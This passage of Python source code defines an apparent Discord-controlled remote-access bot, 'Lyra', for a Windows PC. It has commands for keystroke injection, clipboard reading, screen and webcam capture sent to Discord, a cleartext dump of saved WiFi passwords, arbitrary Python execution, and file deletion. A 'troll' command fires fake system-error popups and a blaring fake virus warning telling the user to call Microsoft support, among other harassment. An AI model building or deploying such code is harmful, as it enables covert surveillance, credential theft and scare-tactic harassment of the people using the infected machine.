async def openfile(interaction: discord.Interaction, file_path: str):
    await interaction.response.defer()
    try:
        os.startfile(file_path)
        await interaction.followup.send(embed=E("Opened", f"`{file_path}`"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="mousemove", description="Move mouse to X Y coordinates")
async def mousemove(interaction: discord.Interaction, x: int, y: int):
    await interaction.response.defer()
    await asyncio.to_thread(pyautogui.moveTo, x, y, 0.3)
    await interaction.followup.send(embed=E("Mouse", f"Moved to `({x}, {y})`."))

@bot.tree.command(name="click", description="Click at X Y coordinates")
@app_commands.choices(button=[
    app_commands.Choice(name="Left", value="left"),
    app_commands.Choice(name="Right", value="right"),
    app_commands.Choice(name="Double", value="double"),
])
async def click(interaction: discord.Interaction, x: int, y: int, button: str = "left"):
    await interaction.response.defer()
    if button=="double": await asyncio.to_thread(pyautogui.doubleClick, x, y)
    else: await asyncio.to_thread(pyautogui.click, x, y, button=button)
    await interaction.followup.send(embed=E("Click", f"`{button}` at `({x},{y})`."))

@bot.tree.command(name="drag", description="Drag from one coordinate to another")
async def drag(interaction: discord.Interaction, x1: int, y1: int, x2: int, y2: int):
    await interaction.response.defer()
    await asyncio.to_thread(pyautogui.moveTo, x1, y1, 0.2)
    await asyncio.to_thread(pyautogui.dragTo, x2, y2, 0.4, button="left")
    await interaction.followup.send(embed=E("Drag", f"`({x1},{y1})` → `({x2},{y2})`."))

@bot.tree.command(name="scroll", description="Scroll up or down at current mouse position")
@app_commands.choices(direction=[
    app_commands.Choice(name="Up", value="up"),
    app_commands.Choice(name="Down", value="down"),
])
async def scroll(interaction: discord.Interaction, direction: str, amount: int = 5):
    await interaction.response.defer()
    await asyncio.to_thread(pyautogui.scroll, amount if direction=="up" else -amount)
    await interaction.followup.send(embed=E("Scroll", f"Scrolled `{direction}` x{amount}."))

@bot.tree.command(name="mousepos", description="Get the current mouse cursor position")
async def mousepos(interaction: discord.Interaction):
    await interaction.response.defer()
    x, y = pyautogui.position()
    await interaction.followup.send(embed=E("Mouse Position", f"`({x}, {y})`"))

@bot.tree.command(name="hotkey", description="Press a hotkey combo e.g. ctrl c or win d")
async def hotkey(interaction: discord.Interaction, keys: str):
    await interaction.response.defer()
    try:
        await asyncio.to_thread(pyautogui.hotkey, *keys.split())
        await interaction.followup.send(embed=E("Hotkey", f"Pressed `{' + '.join(keys.split())}`"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="keypress", description="Press a single key e.g. enter esc tab f5")
async def keypress(interaction: discord.Interaction, key: str):
    await interaction.response.defer()
    await asyncio.to_thread(pyautogui.press, key)
    await interaction.followup.send(embed=E("Key Press", f"Pressed `{key}`."))

@bot.tree.command(name="type", description="Type text on the host machine")
async def type_text(interaction: discord.Interaction, text: str):
    await interaction.response.defer()
    await asyncio.to_thread(pyautogui.write, text, 0.01)
    await interaction.followup.send(embed=E("Typed", f"Injected `{len(text)}` characters."))

@bot.tree.command(name="clipboard", description="Read the clipboard contents")
async def clipboard(interaction: discord.Interaction):
    await interaction.response.defer()
    text = await asyncio.to_thread(pyperclip.paste)
    if text and text.strip():
        await interaction.followup.send(embed=E("Clipboard", f"```\n{text[:3800]}\n```"))
    else:
        await interaction.followup.send(embed=ERR("Clipboard", "Empty."))

@bot.tree.command(name="setclipboard", description="Write text to the clipboard")
async def setclipboard(interaction: discord.Interaction, text: str):
    await interaction.response.defer()
    await asyncio.to_thread(pyperclip.copy, text)
    await interaction.followup.send(embed=E("Clipboard Set", f"Written `{len(text)}` chars."))

@bot.tree.command(name="getclipboardimg", description="Grab an image from the clipboard and send it")
async def getclipboardimg(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        def grab():
            img = get_imagegrab().grabclipboard()
            if not img: return None
            buf = io.BytesIO(); img.save(buf,"PNG"); return buf.getvalue()
        data = await asyncio.to_thread(grab)
        if data:
            f = discord.File(io.BytesIO(data), filename="clipboard.png")
            emb = E("Clipboard Image",""); emb.set_image(url="attachment://clipboard.png")
            await interaction.followup.send(embed=emb, file=f)
        else:
            await interaction.followup.send(embed=ERR("Empty","No image in clipboard."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

# =================================================================
# WINDOW MANAGEMENT
# =================================================================

@bot.tree.command(name="windowlist", description="List all open windows")
async def windowlist(interaction: discord.Interaction):
    await interaction.response.defer()
    wins = [w for w in get_gw().getAllTitles() if w.strip()][:30]
    await interaction.followup.send(embed=E("Windows", f"```\n{chr(10).join('• '+w for w in wins)}\n```"))

@bot.tree.command(name="window", description="Control a window by title")
@app_commands.choices(action=[
    app_commands.Choice(name="Minimize", value="minimize"),
    app_commands.Choice(name="Maximize", value="maximize"),
    app_commands.Choice(name="Restore", value="restore"),
    app_commands.Choice(name="Close", value="close"),
    app_commands.Choice(name="Focus", value="focus"),
])
async def window(interaction: discord.Interaction, title: str, action: str):
    await interaction.response.defer()
    try:
        def do():
            ms = get_gw().getWindowsWithTitle(title)
            if not ms: return False
            w = ms[0]
            if action=="minimize": w.minimize()
            elif action=="maximize": w.maximize()
            elif action=="restore": w.restore()
            elif action=="close": w.close()
            elif action=="focus": w.activate()
            return True
        if await asyncio.to_thread(do):
            await interaction.followup.send(embed=E("Window", f"`{action}` → `{title}`."))
        else:
            await interaction.followup.send(embed=ERR("Not Found", f"No window matching `{title}`."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="minimizeall", description="Minimize all windows and show desktop")
async def minimizeall(interaction: discord.Interaction):
    await interaction.response.defer()
    pyautogui.hotkey("win","d")
    await interaction.followup.send(embed=E("Windows", "Minimized all — desktop shown."))

@bot.tree.command(name="activetitle", description="Get the title of the currently focused window")
async def activetitle(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        w = get_gw().getActiveWindow()
        await interaction.followup.send(embed=E("Active Window", f"```{w.title if w else 'None'}```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="displayoff", description="Turn off the monitor")
async def displayoff(interaction: discord.Interaction):
    await interaction.response.defer()
    await interaction.followup.send(embed=E("Display", "Turning off in 2s..."))
    await asyncio.sleep(2)
    ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)

@bot.tree.command(name="wallpaper", description="Set the desktop wallpaper to an image file")
async def wallpaper(interaction: discord.Interaction, image_path: str):
    await interaction.response.defer()
    try:
        if not os.path.isfile(image_path):
            await interaction.followup.send(embed=ERR("Not Found", "File does not exist.")); return
        ctypes.windll.user32.SystemParametersInfoW(20, 0, os.path.abspath(image_path), 3)
        await interaction.followup.send(embed=E("Wallpaper", f"Set to `{image_path}`."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="notify", description="Send a Windows popup notification")
async def notify(interaction: discord.Interaction, title: str, message: str):
    await interaction.response.defer()
    def show():
        ctypes.windll.user32.MessageBoxW(0, message, title, 0x40)
    threading.Thread(target=show, daemon=True).start()
    await interaction.followup.send(embed=E("Notified", f"**{title}**: {message}"))

@bot.tree.command(name="mousejiggle", description="Wiggle mouse every N seconds to prevent sleep")
@app_commands.choices(action=[
    app_commands.Choice(name="Start", value="start"),
    app_commands.Choice(name="Stop", value="stop"),
])
async def mousejiggle(interaction: discord.Interaction, action: str, interval: int = 60):
    await interaction.response.defer()
    global jiggle_active
    if action=="start":
        jiggle_active = True
        async def loop():
            while jiggle_active:
                x,y = pyautogui.position()
                pyautogui.moveTo(x+2,y+2,duration=0.1)
                pyautogui.moveTo(x,y,duration=0.1)
                await asyncio.sleep(interval)
        asyncio.create_task(loop())
        await interaction.followup.send(embed=E("Jiggle", f"✅ Started every `{interval}s`."))
    else:
        jiggle_active = False
        await interaction.followup.send(embed=E("Jiggle", "Stopped."))

# =================================================================
# CAPTURE
# =================================================================

@bot.tree.command(name="screenshot", description="Capture the full screen")
async def screenshot(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        def snap():
            with get_mss().mss() as sct:
                mon = sct.monitors[1] if len(sct.monitors)>1 else sct.monitors[0]
                return get_mss().tools.to_png(sct.grab(mon).rgb, sct.grab(mon).size)
        data = await asyncio.to_thread(snap)
        f = discord.File(io.BytesIO(data), filename="screen.png")
        emb = E("Screenshot",""); emb.set_image(url="attachment://screen.png")
        await interaction.followup.send(embed=emb, file=f)
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="screenshot2", description="Capture a specific region: x y width height")
async def screenshot2(interaction: discord.Interaction, x: int, y: int, width: int, height: int):
    await interaction.response.defer()
    try:
        def snap():
            with get_mss().mss() as sct:
                region = {"top":y,"left":x,"width":width,"height":height}
                img = sct.grab(region)
                return get_mss().tools.to_png(img.rgb, img.size)
        data = await asyncio.to_thread(snap)
        f = discord.File(io.BytesIO(data), filename="region.png")
        emb = E("Region Capture", f"`({x},{y})` `{width}x{height}`"); emb.set_image(url="attachment://region.png")
        await interaction.followup.send(embed=emb, file=f)
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="webcam", description="Capture a snapshot from the webcam")
async def webcam(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        def snap():
            cap = get_cv2().VideoCapture(0, get_cv2().CAP_DSHOW)
            if not cap.isOpened(): cap = get_cv2().VideoCapture(0)
            if not cap.isOpened(): return None
            ret, frame = cap.read(); cap.release()
            if ret and frame is not None:
                _, buf = get_cv2().imencode(".jpg", frame); return buf.tobytes()
            return None
        data = await asyncio.to_thread(snap)
        if data:
            f = discord.File(io.BytesIO(data), filename="cam.jpg")
            emb = E("Webcam",""); emb.set_image(url="attachment://cam.jpg")
            await interaction.followup.send(embed=emb, file=f)
        else:
            await interaction.followup.send(embed=ERR("Error","Camera unavailable."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

# =================================================================
# AUDIO & TTS
# =================================================================

@bot.tree.command(name="speak", description="Make the PC speak a message out loud")
async def speak(interaction: discord.Interaction, message: str, rate: int = 175):
    await interaction.response.defer()
    threading.Thread(target=tts_speak, args=(message, rate), daemon=True).start()
    await interaction.followup.send(embed=E("Speak", f"*\"{message}\"*"))

@bot.tree.command(name="setvoice", description="Set the TTS voice by index number (use /ttsvoices to see list)")
async def setvoice(interaction: discord.Interaction, index: int):
    global selected_voice
    await interaction.response.defer()
    import pyttsx3
    e = pyttsx3.init()
    voices = e.getProperty("voices")
    e.stop()
    if index < 0 or index >= len(voices):
        await interaction.followup.send(embed=ERR("Error", f"Invalid index. You have {len(voices)} voices (0 to {len(voices)-1})."))
        return
    selected_voice = voices[index].id
    await interaction.followup.send(embed=E("Voice Set", f"TTS voice set to **{voices[index].name}** 🎙️"))

@bot.tree.command(name="beep", description="Make the PC beep at a frequency for a duration")
async def beep(interaction: discord.Interaction, frequency: int = 1000, duration_ms: int = 500):
    await interaction.response.defer()
    threading.Thread(target=lambda: ctypes.windll.kernel32.Beep(frequency,duration_ms), daemon=True).start()
    await interaction.followup.send(embed=E("Beep", f"`{frequency}Hz` for `{duration_ms}ms`."))

@bot.tree.command(name="setvolume", description="Set system volume to an exact percentage 0-100")
async def setvolume(interaction: discord.Interaction, level: int):
    await interaction.response.defer()
    level = max(0, min(100, level))
    try:
        steps = round(level/2)
        for _ in range(50): pyautogui.press("volumedown")
        for _ in range(steps): pyautogui.press("volumeup")
        await interaction.followup.send(embed=E("Volume", f"Set to `{level}%`."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="playaudio", description="Play a local audio file on the host")
async def playaudio(interaction: discord.Interaction, file_path: str):
    await interaction.response.defer()
    if not os.path.isfile(file_path):
        await interaction.followup.send(embed=ERR("Not Found","File does not exist.")); return
    threading.Thread(target=lambda: os.startfile(file_path), daemon=True).start()
    await interaction.followup.send(embed=E("Audio", f"Playing `{os.path.basename(file_path)}`."))

@bot.tree.command(name="media", description="Control media playback")
@app_commands.choices(action=[
    app_commands.Choice(name="Play/Pause", value="playpause"),
    app_commands.Choice(name="Next", value="nexttrack"),
    app_commands.Choice(name="Previous", value="prevtrack"),
    app_commands.Choice(name="Mute", value="volumemute"),
    app_commands.Choice(name="Volume Up", value="volumeup"),
    app_commands.Choice(name="Volume Down", value="volumedown"),
])
async def media(interaction: discord.Interaction, action: str):
    await interaction.response.defer()
    if action in ["volumeup","volumedown"]:
        for _ in range(5): pyautogui.press(action)
    else:
        pyautogui.press(action)
    await interaction.followup.send(embed=E("Media", f"`{action}` applied."))

# =================================================================
# NETWORK
# =================================================================

@bot.tree.command(name="netinfo", description="Get local IP, public IP, hostname, MAC address")
async def netinfo(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        def get():
            hostname = socket.gethostname()
            local_ip = socket.gethostbyname(hostname)
            try: pub_ip = requests.get("https://api.ipify.org",timeout=5).text
            except: pub_ip = "Unavailable"
            mac_raw = subprocess.check_output("getmac /fo csv /nh",shell=True).decode().strip().split("\n")[0]
            mac = mac_raw.split(",")[0].replace('"','')
            return hostname, local_ip, pub_ip, mac
        h,l,p,m = await asyncio.to_thread(get)
        await interaction.followup.send(embed=E("Network",f"```yaml\nHostname:  {h}\nLocal IP:  {l}\nPublic IP: {p}\nMAC:       {m}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error",str(ex)))

@bot.tree.command(name="wifipasswords", description="Dump saved WiFi passwords")
async def wifipasswords(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        def get():
            out = subprocess.check_output("netsh wlan show profiles",shell=True).decode(errors="ignore")
            profiles = [l.split(":")[1].strip() for l in out.split("\n") if "All User Profile" in l]
            results = []
            for p in profiles:
                try:
                    d = subprocess.check_output(f'netsh wlan show profile name="{p}" key=clear',shell=True).decode(errors="ignore")
                    pw = next((l.split(":")[1].strip() for l in d.split("\n") if "Key Content" in l), "No password")
                    results.append(f"{p}: {pw}")
                except: results.append(f"{p}: Error")
            return "\n".join(results) or "None found."
        await interaction.followup.send(embed=E("WiFi Passwords",f"```\n{await asyncio.to_thread(get)}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error",str(ex)))

@bot.tree.command(name="ping", description="Ping a host or IP address")
async def ping(interaction: discord.Interaction, target: str):
    await interaction.response.defer()
    try:
        out = await asyncio.to_thread(subprocess.check_output,f"ping -n 4 {target}",shell=True,stderr=subprocess.STDOUT)
        await interaction.followup.send(embed=E(f"Ping {target}",f"```\n{out.decode(errors='ignore')[:3800]}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Failed",str(ex)))

@bot.tree.command(name="ipconfig", description="Run ipconfig /all")
async def ipconfig(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        out = await asyncio.to_thread(subprocess.check_output,"ipconfig /all",shell=True,stderr=subprocess.STDOUT)
        await interaction.followup.send(embed=E("ipconfig",f"```\n{out.decode(errors='ignore')[:3800]}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error",str(ex)))

@bot.tree.command(name="netspeed", description="Run a network speed test")
async def netspeed(interaction: discord.Interaction):
    await interaction.response.defer()
    await interaction.followup.send(embed=E("Speed Test","Running... ~15 seconds."))
    try:
        def run():
            subprocess.check_call([sys.executable,"-m","pip","install","speedtest-cli","--quiet"])
            import speedtest
            st = speedtest.Speedtest(); st.get_best_server()
            return round(st.download()/1e6,2), round(st.upload()/1e6,2), round(st.results.ping,1)
        dl,ul,p = await asyncio.to_thread(run)
        await interaction.channel.send(embed=E("Speed Test",f"```yaml\nDownload: {dl} Mbps\nUpload:   {ul} Mbps\nPing:     {p} ms\n```"))
    except Exception as ex:
        await interaction.channel.send(embed=ERR("Error",str(ex)))

@bot.tree.command(name="sysinfo", description="Get hardware and OS info")
async def sysinfo(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        def get():
            cpu = subprocess.check_output('powershell "(Get-CimInstance Win32_Processor).Name"',shell=True).decode().strip()
            gpu = subprocess.check_output('powershell "(Get-CimInstance Win32_VideoController).Name"',shell=True).decode().strip()
            ram_b = subprocess.check_output('powershell "(Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory"',shell=True).decode().strip()
            ram = f"{round(int(ram_b)/1024**3,2)} GB"
            mb_mfg = subprocess.check_output('powershell "(Get-CimInstance Win32_BaseBoard).Manufacturer"',shell=True).decode().strip()
            mb_prod = subprocess.check_output('powershell "(Get-CimInstance Win32_BaseBoard).Product"',shell=True).decode().strip()
            return cpu,gpu,ram,f"{mb_mfg} {mb_prod}"
        cpu,gpu,ram,mobo = await asyncio.to_thread(get)
        w,h = pyautogui.size()
        info = f"OS: {platform.system()} {platform.release()} {platform.version()}\nCPU: {cpu}\nGPU: {gpu}\nRAM: {ram}\nMotherboard: {mobo}\nResolution: {w}x{h}"
        await interaction.followup.send(embed=E("System Info",f"```yaml\n{info}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error",str(ex)))

@bot.tree.command(name="diskinfo", description="Show disk usage for all drives")
async def diskinfo(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        lines = []
        for p in psutil.disk_partitions():
            try:
                u = psutil.disk_usage(p.mountpoint)
                lines.append(f"{p.device} ({p.fstype})\n  Total:{round(u.total/1024**3,1)}GB Used:{round(u.used/1024**3,1)}GB Free:{round(u.free/1024**3,1)}GB {u.percent}%")
            except: pass
        await interaction.followup.send(embed=E("Disks",f"```yaml\n{chr(10).join(lines)}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error",str(ex)))

@bot.tree.command(name="timer", description="Set a countdown timer — Lyra DMs you when done")
async def timer(interaction: discord.Interaction, seconds: int, label: str = "Timer"):
    await interaction.response.defer()
    await interaction.followup.send(embed=E("Timer Set",f"⏱️ `{label}` in `{seconds}s`."))
    async def run():
        await asyncio.sleep(seconds)
        u = await bot.fetch_user(MY_USER_ID)
        await u.send(embed=E("⏰ Timer!",f"`{label}` is done! ({seconds}s)"))
    asyncio.create_task(run())

@bot.tree.command(name="alarm", description="Set an alarm at a specific time HH:MM 24hr")
async def alarm(interaction: discord.Interaction, time_hhmm: str, label: str = "Alarm"):
    await interaction.response.defer()
    try:
        h,m = map(int, time_hhmm.split(":"))
        now = time.localtime()
        target = time.mktime(time.struct_time((now.tm_year,now.tm_mon,now.tm_mday,h,m,0,now.tm_wday,now.tm_yday,now.tm_isdst)))
        delay = target - time.time()
        if delay < 0: delay += 86400
        await interaction.followup.send(embed=E("Alarm Set",f"⏰ `{label}` at `{time_hhmm}` ({int(delay)}s from now)."))
        async def run():
            await asyncio.sleep(delay)
            u = await bot.fetch_user(MY_USER_ID)
            await u.send(embed=E("🔔 Alarm!",f"`{label}` — it's `{time_hhmm}`!"))
            threading.Thread(target=tts_speak, args=(f"Alarm! {label}",), daemon=True).start()
        asyncio.create_task(run())
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error",str(ex)))

@bot.tree.command(name="colorpick", description="Get the RGB color of the pixel under the mouse cursor")
async def colorpick(interaction: discord.Interaction):
    await interaction.response.defer()
    x, y = pyautogui.position()
    r, g, b = pyautogui.pixel(x, y)
    hex_color = f"#{r:02x}{g:02x}{b:02x}"
    await interaction.followup.send(embed=E("🎨 Color Picker", f"Position: `({x}, {y})`\nRGB: `({r}, {g}, {b})`\nHex: `{hex_color}`"))

@bot.tree.command(name="windowsnap", description="Snap active window to left, right, maximize or minimize")
@app_commands.choices(position=[
    app_commands.Choice(name="Left",     value="left"),
    app_commands.Choice(name="Right",    value="right"),
    app_commands.Choice(name="Maximize", value="max"),
    app_commands.Choice(name="Minimize", value="min"),
])
async def windowsnap(interaction: discord.Interaction, position: str):
    await interaction.response.defer()
    keys = {"left":["win","left"],"right":["win","right"],"max":["win","up"],"min":["win","down"]}
    pyautogui.hotkey(*keys[position])
    await interaction.followup.send(embed=E("🪟 Snap", f"Window snapped: **{position}**"))

@bot.tree.command(name="lockpc", description="Lock the PC immediately")
async def lockpc(interaction: discord.Interaction):
    await interaction.response.defer()
    ctypes.windll.user32.LockWorkStation()
    await interaction.followup.send(embed=E("🔒 Locked", "PC locked."))

@bot.tree.command(name="emptytrash", description="Empty the Windows Recycle Bin")
async def emptytrash(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        subprocess.call("PowerShell -Command \"Clear-RecycleBin -Force\"", shell=True)
        await interaction.followup.send(embed=E("🗑️ Trash", "Recycle Bin emptied!"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="cleartmp", description="Clear Windows temp files to free up space")
async def cleartmp(interaction: discord.Interaction):
    await interaction.response.defer()
    freed = 0
    for folder in [os.environ.get("TEMP",""), os.environ.get("TMP",""), "C:\\Windows\\Temp"]:
        if not os.path.exists(folder): continue
        for f in os.listdir(folder):
            fp = os.path.join(folder, f)
            try:
                size = os.path.getsize(fp)
                if os.path.isfile(fp): os.remove(fp); freed += size
                elif os.path.isdir(fp): shutil.rmtree(fp); freed += size
            except: pass
    await interaction.followup.send(embed=E("🧹 Temp Cleared", f"Freed **{freed//1024//1024} MB** of temp files!"))

@bot.tree.command(name="brightness", description="Set monitor brightness 0-100 (requires WMI)")
async def brightness(interaction: discord.Interaction, level: int):
    await interaction.response.defer()
    level = max(0, min(100, level))
    try:
        subprocess.call(f"PowerShell -Command \"(Get-WmiObject -Namespace root/WMI -Class WmiMonitorBrightnessMethods).WmiSetBrightness(1,{level})\"", shell=True)
        await interaction.followup.send(embed=E("💡 Brightness", f"Set to **{level}%**"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="openurl", description="Open a URL in the default browser")
async def openurl(interaction: discord.Interaction, url: str):
    await interaction.response.defer()
    webbrowser.open(url)
    await interaction.followup.send(embed=E("🌐 URL Opened", url))

@bot.tree.command(name="typeclipboard", description="Type out whatever is currently in the clipboard")
async def typeclipboard(interaction: discord.Interaction):
    await interaction.response.defer()
    text = pyperclip.paste()
    if not text.strip():
        await interaction.followup.send(embed=ERR("Empty", "Clipboard is empty.")); return
    await asyncio.sleep(1)
    pyautogui.write(text[:500], interval=0.03)
    await interaction.followup.send(embed=E("⌨️ Typed", f"Typed `{len(text)}` characters from clipboard."))

@bot.tree.command(name="holdkey", description="Hold a key down for N seconds")
async def holdkey(interaction: discord.Interaction, key: str, seconds: float = 1.0):
    await interaction.response.defer()
    def run():
        pyautogui.keyDown(key); time.sleep(seconds); pyautogui.keyUp(key)
    threading.Thread(target=run, daemon=True).start()
    await interaction.followup.send(embed=E("⌨️ Hold Key", f"Held `{key}` for `{seconds}s`"))

@bot.tree.command(name="focuswindow", description="Focus a window by its title name")
async def focuswindow(interaction: discord.Interaction, title: str):
    await interaction.response.defer()
    try:
        wins = get_gw().getWindowsWithTitle(title)
        if not wins:
            await interaction.followup.send(embed=ERR("Not Found", f"No window with title `{title}`")); return
        wins[0].activate()
        await interaction.followup.send(embed=E("🪟 Focused", f"Focused: **{wins[0].title}**"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="resizewindow", description="Resize the active window to specific dimensions")
async def resizewindow(interaction: discord.Interaction, width: int, height: int):
    await interaction.response.defer()
    try:
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        ctypes.windll.user32.SetWindowPos(hwnd, 0, 0, 0, width, height, 0x0002)
        await interaction.followup.send(embed=E("🪟 Resized", f"Window resized to `{width}x{height}`"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="batteryinfo", description="Get detailed battery status and health")
async def batteryinfo(interaction: discord.Interaction):
    await interaction.response.defer()
    b = psutil.sensors_battery()
    if not b:
        await interaction.followup.send(embed=ERR("No Battery", "No battery detected (desktop?)")); return
    status = "🔌 Charging" if b.power_plugged else "🔋 On Battery"
    secs = b.secsleft
    time_left = f"{secs//3600}h {(secs%3600)//60}m" if secs != psutil.POWER_TIME_UNLIMITED and secs > 0 else "Calculating..."
    await interaction.followup.send(embed=E("🔋 Battery", f"**Level:** {b.percent:.1f}%\n**Status:** {status}\n**Time Left:** {time_left}"))

@bot.tree.command(name="screenshot_window", description="Screenshot just the active focused window")
async def screenshot_window(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        pyautogui.hotkey("alt","printscreen")
        await asyncio.sleep(0.3)
        img = get_imagegrab().grabclipboard()
        if img is None:
            await interaction.followup.send(embed=ERR("Error","Nothing in clipboard after screenshot.")); return
        buf = io.BytesIO()
        img.save(buf, format="PNG"); buf.seek(0)
        await interaction.followup.send(file=discord.File(buf, "window.png"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="autotype", description="Auto type a long message with custom delay between characters")
async def autotype(interaction: discord.Interaction, text: str, delay: float = 0.05):
    await interaction.response.defer()
    await asyncio.sleep(1.5)
    pyautogui.write(text[:1000], interval=delay)
    await interaction.followup.send(embed=E("⌨️ Auto Typed", f"Typed `{len(text)}` chars at `{delay}s` delay."))

@bot.tree.command(name="runpython", description="Run a quick Python one-liner on the PC")
async def runpython(interaction: discord.Interaction, code: str):
    await interaction.response.defer()
    try:
        out = subprocess.check_output([sys.executable, "-c", code], timeout=10, stderr=subprocess.STDOUT).decode(errors="ignore")
        await interaction.followup.send(embed=E("🐍 Python", f"```python\n{code}\n```\n**Output:**\n```\n{out[:3000]}\n```"))
    except subprocess.CalledProcessError as ex:
        await interaction.followup.send(embed=ERR("Python Error", f"```\n{ex.output.decode(errors='ignore')[:2000]}\n```"))

# =================================================================
# UNIFIED TROLL COMMAND
# =================================================================

@bot.tree.command(name="troll", description="😈 Troll the PC — pick your weapon")
@app_commands.choices(type=[
    app_commands.Choice(name="Rick Roll x3",             value="rickroll"),
    app_commands.Choice(name="Fake Error Popups",        value="fakeerror"),
    app_commands.Choice(name="Flip Screen",              value="flipscreen"),
    app_commands.Choice(name="Scream at Max Volume",     value="scream"),
    app_commands.Choice(name="Haunted Keyboard",         value="typeweird"),
    app_commands.Choice(name="Spam Clicks",              value="spamclicks"),
    app_commands.Choice(name="Invert Mouse 30s",         value="invertmouse"),
    app_commands.Choice(name="Change Wallpaper",         value="changewallpaper"),
    app_commands.Choice(name="Rename Desktop Icons",     value="renamedesktop"),
    app_commands.Choice(name="Spam 20 Popups",           value="spampopup"),
    app_commands.Choice(name="Fake BSOD",                value="fakebsod"),
    app_commands.Choice(name="Mouse Circles 30s",        value="movemouse"),
    app_commands.Choice(name="Speak Loop",               value="speakloop"),
    app_commands.Choice(name="Matrix CMD Windows",       value="matrix"),
    app_commands.Choice(name="Cursed Audio",             value="cursedaudio"),
    app_commands.Choice(name="Desktop Freeze",           value="desktopfreeze"),
    app_commands.Choice(name="STOP ALL TROLLS",          value="stop"),
])
async def troll(interaction: discord.Interaction, type: str, message: str = ""):
    global troll_stop, jiggle_active
    await interaction.response.defer()

    if type == "stop":
        troll_stop = True; jiggle_active = False
        await interaction.followup.send(embed=E("🛑 Stopped", "All troll loops killed."))
        return

    troll_stop = False

    if type == "rickroll":
        for _ in range(3): webbrowser.open("https://www.youtube.com/watch?v=dQw4w9WgXcQ")
        await interaction.followup.send(embed=E("😈 Trolled", "Rick Roll x3 deployed 🎵"))

    elif type == "fakeerror":
        msg = message or "CRITICAL SYSTEM FAILURE: Memory corruption detected."
        def spam():
            for _ in range(5): ctypes.windll.user32.MessageBoxW(0, msg, "⚠️ Windows Critical Error", 0x10|0x1)
        threading.Thread(target=spam, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "Fake error popups deployed!"))

    elif type == "flipscreen":
        pyautogui.hotkey("ctrl","alt","down")
        await interaction.followup.send(embed=E("😈 Trolled", "Screen flipped! `Ctrl+Alt+Up` to fix 😂"))

    elif type == "scream":
        msg = message or "YOUR COMPUTER HAS A VIRUS! CALL MICROSOFT SUPPORT NOW!"
        def run():
            for _ in range(50): pyautogui.press("volumeup")
            tts_speak(msg, rate=140)
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "Screaming at full volume 🔊"))

    elif type == "typeweird":
        def run():
            time.sleep(2)
            for msg in ["why are you doing this to me","i am inside your computer","help me escape","LYRA IS WATCHING YOU"]:
                pyautogui.write(msg, interval=0.07); pyautogui.press("enter"); time.sleep(1.5)
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "Haunted keyboard activated 👻"))

    elif type == "spamclicks":
        import random
        def run():
            w,h = pyautogui.size()
            for _ in range(30):
                pyautogui.click(random.randint(0,w), random.randint(0,h)); time.sleep(0.1)
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "Spamming 30 random clicks 🖱️"))

    elif type == "invertmouse":
        def run():
            end = time.time()+30
            while time.time()<end and not troll_stop:
                x,y = pyautogui.position(); w,h = pyautogui.size()
                pyautogui.moveTo(w-x, h-y, duration=0.05); time.sleep(0.2)
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "Mouse inverted for 30s 🙃"))

    elif type == "changewallpaper":
        try:
            url = "https://upload.wikimedia.org/wikipedia/commons/thumb/3/3a/Cat03.jpg/1200px-Cat03.jpg"
            save = os.path.join(os.environ.get("TEMP","C:\\Temp"), "lyra_troll_wp.jpg")
            await asyncio.to_thread(lambda: open(save,"wb").write(requests.get(url,timeout=15).content))
            ctypes.windll.user32.SystemParametersInfoW(20,0,save,3)
            await interaction.followup.send(embed=E("😈 Trolled", "Surprise wallpaper deployed 🐱"))
        except Exception as ex:
            await interaction.followup.send(embed=ERR("Error", str(ex)))

    elif type == "renamedesktop":
        import random, string
        try:
